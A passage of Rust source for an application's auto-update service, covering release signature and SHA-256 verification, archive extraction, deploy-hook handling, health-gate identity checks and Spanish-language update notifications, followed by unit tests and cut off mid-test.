fn windows_toast(title: &str, body: &str) -> bool {
    use std::os::windows::process::CommandExt as _;
    const CREATE_NO_WINDOW: u32 = 0x0800_0000;
    const SCRIPT: &str = r#"
$ErrorActionPreference = 'Stop'
[void][Windows.UI.Notifications.ToastNotificationManager, Windows.UI.Notifications, ContentType = WindowsRuntime]
$xml = [Windows.UI.Notifications.ToastNotificationManager]::GetTemplateContent('ToastText02')
$text = $xml.GetElementsByTagName('text')
[void]$text.Item(0).AppendChild($xml.CreateTextNode($env:TOAST_TITLE))
[void]$text.Item(1).AppendChild($xml.CreateTextNode($env:TOAST_BODY))
$app = '{1AC14E77-02E7-4E5D-B744-2EB1AE5198B7}\WindowsPowerShell\v1.0\powershell.exe'
[Windows.UI.Notifications.ToastNotificationManager]::CreateToastNotifier($app).Show([Windows.UI.Notifications.ToastNotification]::new($xml))
"#;
    if cfg!(test) {
        return false;
    }
    let short: String = body.chars().take(200).collect();
    std::process::Command::new("powershell.exe")
        .args(["-NoProfile", "-NonInteractive", "-Command", SCRIPT])
        .env("TOAST_TITLE", title)
        .env("TOAST_BODY", short)
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .creation_flags(CREATE_NO_WINDOW)
        .spawn()
        .is_ok()
}

/// Exit once the current response and log lines had time to leave.
fn exit_soon() {
    tokio::spawn(async {
        tokio::time::sleep(Duration::from_millis(250)).await;
        std::process::exit(0);
    });
}

fn normalize_version(version: &str) -> Vec<u64> {
    version
        .trim()
        .trim_start_matches('v')
        .split(|c: char| !(c.is_ascii_digit()))
        .filter(|part| !part.is_empty())
        .map(|part| part.parse::<u64>().unwrap_or(0))
        .collect()
}

fn compare_version_parts(current: &[u64], latest: &[u64]) -> std::cmp::Ordering {
    for index in 0..current.len().max(latest.len()) {
        match current
            .get(index)
            .copied()
            .unwrap_or(0)
            .cmp(&latest.get(index).copied().unwrap_or(0))
        {
            std::cmp::Ordering::Equal => continue,
            ordering => return ordering,
        }
    }
    std::cmp::Ordering::Equal
}

#[derive(Debug, Clone, Serialize, Deserialize)]
struct PendingReleaseMetadata {
    tag_name: String,
    previous_version: String,
    title: String,
    body: String,
    improvements: Vec<String>,
    release_url: String,
}

fn state_file_path() -> PathBuf {
    if let Ok(dir) = std::env::var("XAVIER_DATA_DIR") {
        PathBuf::from(dir).join(".last_main_sha")
    } else {
        PathBuf::from(".last_main_sha")
    }
}

fn pending_release_meta_path(slot_mgr: Option<&SlotManager>) -> PathBuf {
    if let Some(mgr) = slot_mgr {
        return mgr.config().base_dir.join(".pending_release_meta.json");
    }
    state_file_path()
        .parent()
        .filter(|p| !p.as_os_str().is_empty())
        .map(|p| p.join(".pending_release_meta.json"))
        .unwrap_or_else(|| PathBuf::from(".pending_release_meta.json"))
}

fn save_pending_release_meta(
    slot_mgr: Option<&SlotManager>,
    meta: &PendingReleaseMetadata,
) -> Result<()> {
    let path = pending_release_meta_path(slot_mgr);
    if let Some(parent) = path.parent() {
        std::fs::create_dir_all(parent)?;
    }
    let tmp = path.with_extension("json.tmp");
    let json = serde_json::to_string_pretty(meta)?;
    // #4264 M2 leftovers: remove the tmp file on write failure too.
    if let Err(e) = std::fs::write(&tmp, &json) {
        if let Err(unlink_err) = std::fs::remove_file(&tmp) {
            if unlink_err.kind() != std::io::ErrorKind::NotFound {
                warn!(
                    "AutoUpdateService: pending-meta write failed ({e}) and tmp cleanup also failed ({unlink_err}): {:?}",
                    tmp
                );
            }
        }
        return Err(e).context("write pending release meta tmp");
    }
    // #4264 H1c: do not leak the .tmp file when the rename fails.
    if let Err(e) = std::fs::rename(&tmp, &path) {
        if let Err(unlink_err) = std::fs::remove_file(&tmp) {
            if unlink_err.kind() != std::io::ErrorKind::NotFound {
                warn!(
                    "AutoUpdateService: pending-meta rename failed ({e}) and tmp cleanup also failed ({unlink_err}): {:?}",
                    tmp
                );
            }
        }
        return Err(e).context("persist pending release meta");
    }
    Ok(())
}

fn take_pending_release_meta(
    slot_mgr: Option<&SlotManager>,
    expected_sha: &str,
) -> Option<PendingReleaseMetadata> {
    let path = pending_release_meta_path(slot_mgr);
    let content = std::fs::read_to_string(&path).ok()?;
    let _ = std::fs::remove_file(&path);
    let parsed: PendingReleaseMetadata = serde_json::from_str(&content).ok()?;
    if parsed.tag_name == expected_sha {
        Some(parsed)
    } else {
        None
    }
}

fn clear_pending_release_meta(slot_mgr: Option<&SlotManager>) {
    let path = pending_release_meta_path(slot_mgr);
    if let Err(e) = std::fs::remove_file(&path) {
        if e.kind() != std::io::ErrorKind::NotFound {
            warn!(
                "AutoUpdateService: failed to clear pending release meta {:?}: {e}",
                path
            );
        }
    }
}

/// Resolve the local HTTP health-check port for the Sentinel Health Gate.
/// Precedence: non-empty `XAVIER_PORT` -> non-empty `PORT` -> `"8006"`.
pub fn resolve_sentinel_health_port() -> String {
    resolve_sentinel_health_port_from(
        std::env::var("XAVIER_PORT").ok().as_deref(),
        std::env::var("PORT").ok().as_deref(),
    )
}

fn resolve_sentinel_health_port_from(xavier_port: Option<&str>, port: Option<&str>) -> String {
    for candidate in [xavier_port, port].into_iter().flatten() {
        let trimmed = candidate.trim();
        if !trimmed.is_empty() {
            return trimmed.to_string();
        }
    }
    "8006".to_string()
}

pub fn get_last_known_sha() -> Option<String> {
    let path = state_file_path();
    if path.exists() {
        std::fs::read_to_string(path)
            .ok()
            .map(|s| s.trim().to_string())
    } else {
        None
    }
}

/// Persist the last-known SHA. Failures are returned to the caller
/// (#4264 M1): most callers must log loudly instead of silently swallowing
/// a failed write, which would otherwise re-dispatch or mis-report later.
pub fn save_last_known_sha(sha: &str) -> Result<()> {
    let path = state_file_path();
    if let Some(parent) = path.parent() {
        if !parent.as_os_str().is_empty() {
            std::fs::create_dir_all(parent)
                .with_context(|| format!("create data dir for last-known SHA {:?}", parent))?;
        }
    }
    std::fs::write(&path, sha.trim())
        .with_context(|| format!("write last-known SHA to {:?}", path))?;
    Ok(())
}

fn resolve_home_dir_from(home: Option<String>, user_profile: Option<String>) -> Option<PathBuf> {
    [home, user_profile]
        .into_iter()
        .flatten()
        .map(|v| v.trim().to_string())
        .find(|v| !v.is_empty())
        .map(PathBuf::from)
}

fn build_stamp_path_with(target_dir: Option<&str>, home_dir: Option<PathBuf>) -> PathBuf {
    let target_dir = target_dir
        .map(str::trim)
        .filter(|v| !v.is_empty())
        .map(PathBuf::from)
        .unwrap_or_else(|| {
            home_dir
                .filter(|p| !p.as_os_str().is_empty())
                .unwrap_or_else(|| PathBuf::from("."))
                .join(".cache")
                .join("xavier-target")
        });
    target_dir.join(".build-sha")
}

/// Path of the deploy build stamp (`$XAVIER_TARGET_DIR/.build-sha`, default
/// `~/.cache/xavier-target/.build-sha`). Since #4264 H2a-2 the deploy
/// script writes two tokens there — HEAD SHA and the sha256 of the
/// installed binary — only after stop+cp+mv succeed, and removes it on
/// rollback. `--skip-build` fails closed unless the stamp parses, names
/// the checkout HEAD, and its hash matches the cached binary bytes.
fn build_stamp_path() -> PathBuf {
    let target_dir = std::env::var("XAVIER_TARGET_DIR").ok();
    let home_dir = resolve_home_dir_from(
        std::env::var("HOME").ok(),
        std::env::var("USERPROFILE").ok(),
    )
    .or_else(dirs::home_dir);
    build_stamp_path_with(target_dir.as_deref(), home_dir)
}

/// Parsed build stamp: (HEAD SHA, sha256 of installed bytes). Old
/// sha-only stamps (or unparseable files) yield `None` — the stamp
/// identity branch then simply never confirms (fail-safe).
fn build_stamp() -> Option<(String, String)> {
    let content = std::fs::read_to_string(build_stamp_path()).ok()?;
    let mut tokens = content.split_whitespace();
    let sha = tokens.next()?.trim().to_string();
    let hash = tokens.next()?.trim().to_string();
    if sha.is_empty() || hash.is_empty() {
        return None;
    }
    Some((sha, hash))
}

/// Streaming sha256 hex of a file's bytes (for stamp identity binding).
fn sha256_hex_of_file(path: &Path) -> Option<String> {
    use std::io::Read as _;
    let mut file = std::fs::File::open(path).ok()?;
    let mut hasher = Sha256::new();
    let mut buf = [0u8; 64 * 1024];
    loop {
        let n = file.read(&mut buf).ok()?;
        if n == 0 {
            break;
        }
        hasher.update(&buf[..n]);
    }
    Some(
        hasher
            .finalize()
            .into_iter()
            .map(|b| format!("{:02x}", b))
            .collect(),
    )
}

/// Parse a persisted slot name back into a BinarySlot (exact match only).
fn binary_slot_from_name(name: &str) -> Option<BinarySlot> {
    match name.trim() {
        "slot_a" => Some(BinarySlot::SlotA),
        "slot_b" => Some(BinarySlot::SlotB),
        _ => None,
    }
}

/// Strict dotted-numeric version equality (#4264 H2a): strip a single
/// leading `v` from both sides, then require both to be exactly
/// `digits(.digits)*` with identical segments. Qualifiers (`-dev`,
/// `-alpha2`), extra segments and malformed values never match, so a
/// pre-release or differently-segmented running binary cannot confirm a
/// release candidate.
fn strict_version_eq(a: &str, b: &str) -> bool {
    fn parse(v: &str) -> Option<Vec<u64>> {
        let v = v.trim().strip_prefix('v').unwrap_or_else(|| v.trim());
        if v.is_empty() {
            return None;
        }
        v.split('.')
            .map(|seg| {
                if seg.is_empty() || !seg.chars().all(|c| c.is_ascii_digit()) {
                    return None;
                }
                seg.parse::<u64>().ok()
            })
            .collect()
    }
    match (parse(a), parse(b)) {
        (Some(x), Some(y)) => x == y,
        _ => false,
    }
}

/// Identity confirmation for the Sentinel health gate (#4264 H2).
///
/// HTTP 200 from `/health` only proves *something* healthy is serving —
/// possibly the previous binary when the deploy hook died before
/// installing. The shipped systemd units launch `%h/.local/bin/xavier`
/// (packaging/linux/xavier-user.service), which the deploy hook installs;
/// the slot active symlink is not the ExecStart in any shipped unit.
/// Valid identity evidence is therefore composite:
/// 1. the running executable canonicalizes to the candidate slot binary
///    (slot-launch installs where ExecStart follows the active symlink), or
///    canonicalizes to `slot_mgr.active_binary_path()` with bytes matching the
///    candidate slot binary by SHA-256 (copy-swapped installs on non-Unix
///    platforms such as Windows), or
/// 2. git mode: the deploy build stamp names the candidate commit SHA
///    AND its sha256 equals the running executable's bytes (since #4264
///    H2a-2 the stamp binds HEAD to installed bytes: written only after
///    stop+cp+mv succeed, removed on rollback or install-chain failure.
///    A merely-built cache, a rolled-back deploy, or bytes swapped in by
///    the watchdog cannot match both tokens. Residual window: between
///    the install rename and the stamp rename, the previous stamp+hash
///    mismatch the new exe, so identity fails and the gate rolls back —
///    the fail-safe direction), or
/// 3. release mode: the running binary's version strictly equals the
///    candidate tag (dotted-numeric, qualifiers rejected) and differs
///    from the previously running version.
///
/// Otherwise the candidate is not confirmed running and must not commit.
#[allow(clippy::too_many_arguments)]
fn candidate_identity_confirmed_with(
    exe: Option<&Path>,
    candidate_slot: Option<BinarySlot>,
    slot_mgr: &SlotManager,
    candidate_sha: &str,
    previous_sha: &str,
    current_version: &str,
    stamp: Option<(&str, &str)>,
) -> bool {
    if let (Some(exe), Some(slot)) = (exe, candidate_slot) {
        let candidate_path = slot_mgr.slot_binary_path(slot);
        let canonical = |p: &Path| std::fs::canonicalize(p).unwrap_or_else(|_| p.to_path_buf());
        let canonical_exe = canonical(exe);
        if canonical_exe == canonical(&candidate_path) {
            return true;
        }
        if canonical_exe == canonical(slot_mgr.active_binary_path()) {
            if let (Some(exe_hash), Some(candidate_hash)) =
                (sha256_hex_of_file(exe), sha256_hex_of_file(&candidate_path))
            {
                if exe_hash == candidate_hash {
                    return true;
                }
            }
        }
    }
    let candidate = candidate_sha.trim();
    if let (Some((stamp_sha, stamp_hash)), Some(exe)) = (stamp, exe) {
        if !candidate.is_empty()
            && stamp_sha.trim() == candidate
            && !stamp_hash.trim().is_empty()
            && sha256_hex_of_file(exe).as_deref() == Some(stamp_hash.trim())
        {
            return true;
        }
    }
    strict_version_eq(candidate, current_version) && !strict_version_eq(candidate, previous_sha)
}

/// Production identity probe gathered from the running process.
fn candidate_identity_confirmed(
    slot_mgr: &SlotManager,
    candidate_sha: &str,
    previous_sha: &str,
    candidate_slot_name: &str,
    current_version: &str,
) -> bool {
    candidate_identity_confirmed_with(
        std::env::current_exe().ok().as_deref(),
        binary_slot_from_name(candidate_slot_name),
        slot_mgr,
        candidate_sha,
        previous_sha,
        current_version,
        build_stamp()
            .as_ref()
            .map(|(sha, hash)| (sha.as_str(), hash.as_str())),
    )
}

fn check_local_git_head(repo: &str) -> Option<MainCommitInfo> {
    let output = std::process::Command::new("git")
        .args(["rev-parse", "HEAD"])
        .output()
        .ok()?;

    if !output.status.success() {
        return None;
    }

    let sha = String::from_utf8(output.stdout).ok()?.trim().to_string();
    let short_sha = if sha.len() >= 7 {
        sha[..7].to_string()
    } else {
        sha.clone()
    };

    let msg_output = std::process::Command::new("git")
        .args(["log", "-1", "--pretty=%B"])
        .output()
        .ok()?;
    let message = String::from_utf8(msg_output.stdout).unwrap_or_default();
    let (title, improvements) = parse_improvements(&message);

    Some(MainCommitInfo {
        sha: sha.clone(),
        short_sha,
        title,
        improvements,
        commit_url: format!("https://github.com/{}/commit/{}", repo, sha),
        author: "SWAL Team".to_string(),
        date: jiff::Timestamp::now().to_string(),
    })
}

/// Returns the Rust target triple for the current build platform.
pub fn current_platform_target() -> &'static str {
    if cfg!(all(target_os = "linux", target_arch = "x86_64")) {
        "x86_64-unknown-linux-gnu"
    } else if cfg!(all(target_os = "linux", target_arch = "aarch64")) {
        "aarch64-unknown-linux-gnu"
    } else if cfg!(all(target_os = "macos", target_arch = "aarch64")) {
        "aarch64-apple-darwin"
    } else if cfg!(all(target_os = "macos", target_arch = "x86_64")) {
        "x86_64-apple-darwin"
    } else if cfg!(all(target_os = "windows", target_arch = "x86_64")) {
        "x86_64-pc-windows-msvc"
    } else {
        "unknown-target"
    }
}

fn strip_supported_archive_ext(name: &str, allow_zip: bool) -> Option<&str> {
    if name.ends_with(".sha256") {
        return None;
    }
    if let Some(stem) = name.strip_suffix(".tar.gz") {
        Some(stem)
    } else if allow_zip {
        name.strip_suffix(".zip")
    } else {
        None
    }
}

fn matches_versioned_target_asset(name: &str, prefix: &str, target: &str, allow_zip: bool) -> bool {
    if target.is_empty() {
        return false;
    }
    let Some(stem) = strip_supported_archive_ext(name, allow_zip) else {
        return false;
    };
    let Some(rest) = stem.strip_prefix(prefix) else {
        return false;
    };
    let suffix = format!("-{}", target);
    let Some(version) = rest.strip_suffix(&suffix) else {
        return false;
    };
    !version.is_empty()
        && !version.contains('-')
        && !version.contains('/')
        && version
            .split('.')
            .all(|seg| !seg.is_empty() && seg.chars().all(|c| c.is_ascii_digit()))
}

fn matches_unversioned_target_asset(
    name: &str,
    prefix: &str,
    target: &str,
    allow_zip: bool,
) -> bool {
    if target.is_empty() {
        return false;
    }
    let Some(stem) = strip_supported_archive_ext(name, allow_zip) else {
        return false;
    };
    stem == format!("{}{}", prefix, target)
}

/// Selects the matching platform release archive using exact target matching and
/// optional `XAVIER_UPDATE_CHANNEL` preference (`server` vs default).
pub fn select_platform_asset<'a>(
    assets: &'a [GitHubReleaseAsset],
    target: &str,
) -> Option<&'a GitHubReleaseAsset> {
    let channel = std::env::var("XAVIER_UPDATE_CHANNEL").ok();
    select_platform_asset_for_channel(assets, target, channel.as_deref())
}

/// Selects the matching platform release archive for a specific update channel.
pub fn select_platform_asset_for_channel<'a>(
    assets: &'a [GitHubReleaseAsset],
    target: &str,
    channel: Option<&str>,
) -> Option<&'a GitHubReleaseAsset> {
    let is_server_channel = channel
        .map(|c| c.trim().eq_ignore_ascii_case("server"))
        .unwrap_or(false);

    if is_server_channel {
        assets
            .iter()
            .find(|a| matches_versioned_target_asset(&a.name, "xavier-server-v", target, false))
            .or_else(|| {
                assets.iter().find(|a| {
                    matches_unversioned_target_asset(&a.name, "xavier-server-", target, false)
                })
            })
            .or_else(|| {
                assets
                    .iter()
                    .find(|a| matches_versioned_target_asset(&a.name, "xavier-v", target, true))
            })
            .or_else(|| {
                assets
                    .iter()
                    .find(|a| matches_unversioned_target_asset(&a.name, "xavier-", target, true))
            })
    } else {
        assets
            .iter()
            .find(|a| matches_versioned_target_asset(&a.name, "xavier-v", target, true))
            .or_else(|| {
                assets
                    .iter()
                    .find(|a| matches_unversioned_target_asset(&a.name, "xavier-", target, true))
            })
            .or_else(|| {
                assets.iter().find(|a| {
                    matches_versioned_target_asset(&a.name, "xavier-server-v", target, false)
                })
            })
            .or_else(|| {
                assets.iter().find(|a| {
                    matches_unversioned_target_asset(&a.name, "xavier-server-", target, false)
                })
            })
    }
}

/// minisign public key that signs `SHA256SUMS.txt` on every GitHub release.
pub const RELEASE_SIGNING_PUBLIC_KEY: &str =
    "RWRBGHxtA7gdtA0Iyo7pJSqKroh5scTi2qrZPJ03GMwt6JWCkE5I+FJd";

/// Name of the signed checksum manifest attached to each release.
pub const RELEASE_SUMS_ASSET: &str = "SHA256SUMS.txt";

/// Finds the signed checksum manifest and its minisign signature.
///
/// Per-asset `.sha256` sidecars are for humans only: they come from the same
/// release as the archive, so they cannot decide an update.
pub fn find_signed_checksum_assets(
    assets: &[GitHubReleaseAsset],
) -> Option<(&GitHubReleaseAsset, &GitHubReleaseAsset)> {
    let sig_name = format!("{RELEASE_SUMS_ASSET}.minisig");
    let sums = assets.iter().find(|a| a.name == RELEASE_SUMS_ASSET)?;
    let sig = assets.iter().find(|a| a.name == sig_name)?;
    Some((sums, sig))
}

/// Verifies a minisign signature over the checksum manifest. Fail-closed.
pub fn verify_signed_checksums(sums: &[u8], signature: &str, public_key: &str) -> Result<()> {
    let public_key = minisign_verify::PublicKey::from_base64(public_key)
        .map_err(|e| anyhow!("Fail-closed: invalid release public key: {e}"))?;
    let signature = minisign_verify::Signature::decode(signature)
        .map_err(|e| anyhow!("Fail-closed: invalid checksum signature: {e}"))?;
    public_key
        .verify(sums, &signature, false)
        .map_err(|e| anyhow!("Fail-closed: checksum signature verification failed: {e}"))
}

/// Parses a 64-char hex SHA-256 digest for `asset_name` from a `sha256sum` / `SHA256SUMS.txt` payload.
pub fn parse_sha256_for_asset(content: &str, asset_name: &str) -> Result<String> {
    for line in content.lines() {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        let mut parts = trimmed.split_whitespace();
        if let Some(hash) = parts.next() {
            if hash.len() == 64 && hash.chars().all(|c| c.is_ascii_hexdigit()) {
                if let Some(file_part) = parts.next() {
                    let clean_file = file_part.trim_start_matches('*');
                    let base = Path::new(clean_file)
                        .file_name()
                        .and_then(|n| n.to_str())
                        .unwrap_or(clean_file);
                    if base == asset_name || clean_file == asset_name {
                        return Ok(hash.to_ascii_lowercase());
                    }
                }
            }
        }
    }
    Err(anyhow!(
        "Fail-closed: SHA-256 entry for '{}' not found in checksum payload",
        asset_name
    ))
}

/// Verifies `bytes` against an expected lowercase/uppercase hex SHA-256 digest.
pub fn verify_sha256_bytes(bytes: &[u8], expected_hex: &str) -> Result<()> {
    let expected = expected_hex.trim();
    if expected.len() != 64 || !expected.chars().all(|c| c.is_ascii_hexdigit()) {
        return Err(anyhow!("Fail-closed: invalid expected SHA-256 format"));
    }
    let mut hasher = Sha256::new();
    hasher.update(bytes);
    let actual: String = hasher
        .finalize()
        .into_iter()
        .map(|b| format!("{:02x}", b))
        .collect();
    if !actual.eq_ignore_ascii_case(expected) {
        return Err(anyhow!(
            "Fail-closed: SHA-256 mismatch (expected {}, got {})",
            expected,
            actual
        ));
    }
    Ok(())
}

/// Extracts `binary_name` from a `.tar.gz` or `.zip` release archive.
pub fn extract_binary_from_archive(
    archive_name: &str,
    archive_bytes: &[u8],
    binary_name: &str,
) -> Result<Vec<u8>> {
    if archive_name.ends_with(".tar.gz") || archive_name.ends_with(".tgz") {
        extract_binary_from_targz(archive_bytes, binary_name)
    } else if archive_name.ends_with(".zip") {
        extract_binary_from_zip(archive_bytes, binary_name)
    } else {
        Err(anyhow!(
            "Unsupported release archive format: {}",
            archive_name
        ))
    }
}

fn extract_binary_from_targz(bytes: &[u8], binary_name: &str) -> Result<Vec<u8>> {
    let mut gz = GzDecoder::new(Cursor::new(bytes));
    let mut tar_data = Vec::new();
    gz.read_to_end(&mut tar_data)
        .context("Failed to decompress .tar.gz release archive")?;

    let mut offset = 0usize;
    while offset + 512 <= tar_data.len() {
        let header = &tar_data[offset..offset + 512];
        if header.iter().all(|&b| b == 0) {
            break;
        }
        let name_end = header[..100].iter().position(|&b| b == 0).unwrap_or(100);
        let name = std::str::from_utf8(&header[..name_end]).unwrap_or("");
        let size_str = std::str::from_utf8(&header[124..136])
            .unwrap_or("")
            .trim_matches(|c: char| c == '\0' || c.is_ascii_whitespace());
        let size = usize::from_str_radix(size_str, 8).unwrap_or(0);
        let typeflag = header[156];

        offset += 512;
        if offset + size > tar_data.len() {
            return Err(anyhow!("Truncated .tar.gz entry for '{}'", name));
        }
        let is_regular = typeflag == 0 || typeflag == b'0';
        let base = Path::new(name)
            .file_name()
            .and_then(|n| n.to_str())
            .unwrap_or(name);
        if is_regular && base == binary_name {
            return Ok(tar_data[offset..offset + size].to_vec());
        }
        let padded = (size + 511) & !511;
        offset = offset.saturating_add(padded);
    }

    Err(anyhow!(
        "Binary '{}' not found inside .tar.gz archive",
        binary_name
    ))
}

fn extract_binary_from_zip(bytes: &[u8], binary_name: &str) -> Result<Vec<u8>> {
    let mut archive =
        zip::ZipArchive::new(Cursor::new(bytes)).context("Failed to open .zip release archive")?;
    for i in 0..archive.len() {
        let mut file = archive.by_index(i)?;
        if file.is_dir() {
            continue;
        }
        let file_name = file
            .name()
            .context("Invalid entry name in .zip archive")?
            .into_owned();
        let base = Path::new(&file_name)
            .file_name()
            .and_then(|n| n.to_str())
            .unwrap_or(&file_name);
        if base == binary_name {
            let mut out = Vec::with_capacity(file.size() as usize);
            file.read_to_end(&mut out)?;
            return Ok(out);
        }
    }
    Err(anyhow!(
        "Binary '{}' not found inside .zip archive",
        binary_name
    ))
}

/// Formats a rich changelog notification body for a GitHub Release update.
pub fn format_release_update_body(release: &GitHubRelease, previous_version: &str) -> String {
    let mut body = format!(
        "Xavier pasó de la {} a la {} y el nuevo binario superó la comprobación de salud.",
        previous_version, release.tag_name
    );
    push_release_notes(&mut body, release);
    body
}

/// Append up to six highlights and the release link.
fn push_release_notes(body: &mut String, release: &GitHubRelease) {
    const MAX_CHARS: usize = 160;
    let highlights = release
        .body
        .as_deref()
        .map(|notes| parse_improvements(notes).1)
        .unwrap_or_default();
    if !highlights.is_empty() {
        body.push_str("\n\nNovedades:");
    }
    for item in highlights.iter().take(6) {
        // GitHub notes end in " by @author in <url>"; CHANGELOG entries use bold.
        let text = item.split(" by @").next().unwrap_or(item).replace("**", "");
        let mut short: String = text.chars().take(MAX_CHARS).collect();
        if text.chars().count() > MAX_CHARS {
            short.push('…');
        }
        body.push_str(&format!("\n• {short}"));
    }
    if !release.html_url.is_empty() {
        body.push_str(&format!("\n\nNotas del release: {}", release.html_url));
    }
}

#[cfg(test)]
mod tests {

    fn release_with_notes(notes: &str) -> GitHubRelease {
        serde_json::from_value(serde_json::json!({
            "tag_name": "v2.0.0",
            "html_url": "https://example.com/v2.0.0",
            "body": notes,
        }))
        .unwrap()
    }

    #[test]
    fn the_update_message_shows_both_versions_and_readable_highlights() {
        let body = format_release_update_body(
            &release_with_notes(
                "## What's Changed\n* fix(search): faster by @someone in https://example.com/1\n- **Panel:** clearer\n**Full Changelog**: https://example.com/c",
            ),
            "1.0.0",
        );
        assert!(body.contains("de la 1.0.0 a la v2.0.0"), "{body}");
        assert!(body.contains("• fix(search): faster\n"), "{body}");
        assert!(body.contains("• Panel: clearer"), "{body}");
        assert!(!body.contains("Full Changelog"), "{body}");
        assert!(body.ends_with("https://example.com/v2.0.0"), "{body}");
    }

    #[tokio::test]
    async fn a_recorded_rollback_is_notified_once_per_failure() {
        let dir = tempfile::tempdir().unwrap();
        let sentinel = RollbackSentinel::with_config(SentinelConfig {
            state_file: dir.path().join("sentinel.json"),
            ..SentinelConfig::default()
        });
        let svc = AutoUpdateService::with_current_version("1.0.0").with_resilience(
            SlotManager::new(dir.path(), "xavier-test").unwrap(),
            sentinel.clone(),
        );
        assert!(!svc.notify_recorded_failure().await, "nothing failed yet");

        let mut state = sentinel.load_state();
        state.status = SentinelStatus::RolledBack;
        state.candidate_sha = "v2.0.0".into();
        state.previous_sha = "1.0.0".into();
        state.consecutive_failures = 1;
        sentinel.save_state(&state).unwrap();
        assert!(svc.notify_recorded_failure().await);
        assert!(!svc.notify_recorded_failure().await, "same failure");

        state.consecutive_failures = 2;
        sentinel.save_state(&state).unwrap();
        assert!(svc.notify_recorded_failure().await, "a new failure");
    }

    #[test]
    fn the_update_hook_escapes_the_service_cgroup_when_systemd_run_exists() {
        let direct = build_hook_command(
            false,
            "unit",
            "/opt/deploy.sh",
            &["--skip-build".to_string()],
            None,
        );
        assert_eq!(direct.get_program(), "/opt/deploy.sh");
        assert_eq!(direct.get_args().count(), 1);

        let detached = build_hook_command(
            true,
            "xavier-update-test",
            "/opt/deploy.sh",
            &["--skip-build".to_string()],
            Some("abc123"),
        );
        assert_eq!(detached.get_program(), "systemd-run");
        let args: Vec<_> = detached
            .get_args()
            .map(|a| a.to_string_lossy().to_string())
            .collect();
        assert!(args.iter().any(|a| a == "--user"));
        assert!(args.iter().any(|a| a == "--collect"));
        // Type=exec is what makes a non-executable hook fail closed; the other
        // two keep the hook in the repo directory without $VAR expansion.
        assert!(args.iter().any(|a| a == "--property=Type=exec"));
        assert!(args.iter().any(|a| a == "--same-dir"));
        assert!(args.iter().any(|a| a == "--expand-environment=no"));
        // systemd-run does not forward the client environment to the unit, and
        // the flag is only an option while it sits before the `--` separator.
        let setenv_at = args
            .iter()
            .position(|a| a == "--setenv=XAVIER_TARGET_SHA=abc123")
            .unwrap_or_else(|| panic!("missing --setenv in {args:?}"));
        let separator_at = args
            .iter()
            .position(|a| a == "--")
            .unwrap_or_else(|| panic!("missing -- separator in {args:?}"));
        assert!(
            setenv_at < separator_at,
            "--setenv must come before -- or it becomes a program argument: {args:?}"
        );
        assert!(args
            .windows(2)
            .any(|w| w[0] == "--" && w[1] == "/opt/deploy.sh"));
    }

    #[test]
    fn update_hook_fails_closed_when_the_program_cannot_start() {
        assert!(run_update_hook_or_fail(None, None).is_ok());

        let missing =
            run_update_hook_or_fail(Some("/nonexistent/xavier-update-hook".to_string()), None)
                .expect_err("a hook that does not exist must not count as applied");
        assert!(
            missing.to_string().contains("was not applied"),
            "unexpected error: {missing}"
        );

        // The real incident: the script existed but was not executable, and the
        // old is_file() check plus systemd-run's fork-based success reported it
        // as applied.
        let dir = tempfile::tempdir().unwrap();
        let hook = dir.path().join("deploy.sh");
        std::fs::write(&hook, "#!/bin/sh\nexit 0\n").unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&hook, std::fs::Permissions::from_mode(0o644)).unwrap();
        }
        let not_executable = run_update_hook_or_fail(Some(hook.display().to_string()), None)
            .expect_err("a 0644 hook must not count as applied");
        assert!(
            not_executable.to_string().contains("was not applied"),
            "unexpected error: {not_executable}"
        );
    }

    #[test]
    fn parse_systemd_major_version_reads_the_first_line() {
        assert_eq!(
            parse_systemd_major_version("systemd 256 (256.7)"),
            Some(256)
        );
        assert_eq!(
            parse_systemd_major_version("systemd 253 (253.1)"),
            Some(253)
        );
        // Only the first line is considered.
        assert_eq!(
            parse_systemd_major_version("systemd 254 (254.1)\nsystemd 999 (999.0)"),
            Some(254)
        );
    }

    #[test]
    fn parse_systemd_major_version_rejects_empty_and_malformed_output() {
        assert_eq!(parse_systemd_major_version(""), None);
        assert_eq!(parse_systemd_major_version("   \n"), None);
        assert_eq!(parse_systemd_major_version("systemd"), None);
        assert_eq!(parse_systemd_major_version("systemd abc (1.0)"), None);
        assert_eq!(parse_systemd_major_version("systemd (256.7)"), None);
        assert_eq!(parse_systemd_major_version("systemd 256garbage"), None);
        assert_eq!(parse_systemd_major_version("not-systemd 256"), None);
        // A valid version on a later line does not rescue a bad first line.
        assert_eq!(
            parse_systemd_major_version("garbage\nsystemd 256 (256.7)"),
            None
        );
    }

    #[test]
    fn systemd_run_version_eligibility_gates_at_254() {
        assert!(systemd_run_version_eligible("systemd 256 (256.7)"));
        assert!(systemd_run_version_eligible("systemd 254 (254.1)"));
        assert!(!systemd_run_version_eligible("systemd 253 (253.1)"));
        assert!(!systemd_run_version_eligible("systemd 1 (1.0)"));
        assert!(!systemd_run_version_eligible(""));
        assert!(!systemd_run_version_eligible("garbage"));
    }

    #[test]
    fn bare_hook_resolves_pathext_extension_from_path_dirs() {
        let dir = tempfile::tempdir().unwrap();
        let hook_cmd = dir.path().join("deploy-hook.cmd");
        std::fs::write(&hook_cmd, "@echo off\r\n").unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&hook_cmd, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
        let extensions = parse_pathext(".EXE;.CMD;.BAT;.COM");
        let dirs = vec![dir.path().to_path_buf()];

        // A bare hook name resolves through PATHEXT (`.CMD` matches the
        // lowercase `.cmd` file even on a case-sensitive filesystem).
        let found = find_bare_program_in_path_dirs("deploy-hook", &dirs, &extensions)
            .expect("the hook must resolve through PATHEXT");
        assert!(
            found.as_os_str().eq_ignore_ascii_case(hook_cmd.as_os_str()),
            "{found:?}"
        );
        // Without `.CMD` in the extension list the same file does not resolve.
        assert_eq!(
            find_bare_program_in_path_dirs("deploy-hook", &dirs, &parse_pathext(".EXE;.BAT;.COM")),
            None
        );
        // A name that already carries an extension is only tried verbatim.
        assert_eq!(
            find_bare_program_in_path_dirs("deploy-hook.cmd", &dirs, &extensions),
            Some(hook_cmd)
        );
    }

    #[test]
    fn bare_hook_without_matching_file_resolves_to_none() {
        let dir = tempfile::tempdir().unwrap();
